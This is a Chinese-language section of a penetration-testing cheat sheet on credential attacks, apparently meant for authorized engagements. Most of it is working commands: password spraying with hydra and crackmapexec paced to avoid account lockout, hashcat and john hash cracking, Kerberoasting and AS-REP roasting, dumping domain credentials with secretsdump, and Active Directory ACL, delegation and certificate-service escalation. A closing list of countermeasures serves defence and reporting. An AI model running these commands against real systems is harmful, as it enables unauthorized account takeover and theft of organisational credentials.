## 凭证与身份

命中信号：撞库、口令喷洒、凭证填充、哈希破解、票据滥用、Kerberos、NTLM、OSINT 查人。

### 口令喷洒（注意节奏，慢比快重要）

```bash
# 固定一个弱口令，横向刷用户名，避免触发锁定
hydra -L users.txt -p 'Summer2026!' ssh://TARGET -t 4 -W 3
# 域内：一次只试一遍，等一个锁定窗口再下一轮
crackmapexec smb TARGET -u users.txt -p 'Summer2026!' --continue-on-success
```

判据：先确认锁定策略（`net accounts` / `Get-ADDefaultDomainPasswordPolicy`），单轮尝试数必须小于锁定阈值。

### 哈希

```bash
hashcat -m 1000 ntlm.txt ROCKYOU -r rules/best64.rule -O
hashcat -m 22000 capture.hc22000 WORDLIST -O   # WPA
john --wordlist=WORDLIST --rules hashes.txt
```

NTLM 不能直接 pass-the-hash 到某些服务时，先 `--local-auth` 分辨本地还是域账号。

### Kerberos

```bash
# 找可委派账号
GetUserSPNs.py DOMAIN/USER:PASS -dc-ip DC -request
# 无预认证账号的 AS-REP
GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -format hashcat
# 票据滥用
export KRB5CCNAME=admin.ccache
secretsdump.py -k -no-pass DC.DOMAIN
```

### 域内提权与横向

- ACL 面：`Get-ObjectAcl` 找 `GenericAll` / `WriteDacl` / `ForceChangePassword`。
- 委派：非约束 / 约束 / 基于资源的约束（RBCD）。
- ADCS：`certipy find -u USER@DOMAIN -p PASS -dc-ip DC`，找 `ESC1`/`ESC8`。

### OSINT（只作素材整理）

公开面：WHOIS、证书透明、GitHub 提交邮箱、社交媒体、招聘信息里的技术栈。查人时按「公开信息 → 交叉验证 → 结论分级」写，推断必须标推断。

### 反面清单（写报告时一起给）

MFA 强制、条件访问、禁用 NTLM、LAPS、credential guard、蜜罐账号、异常登录审计。
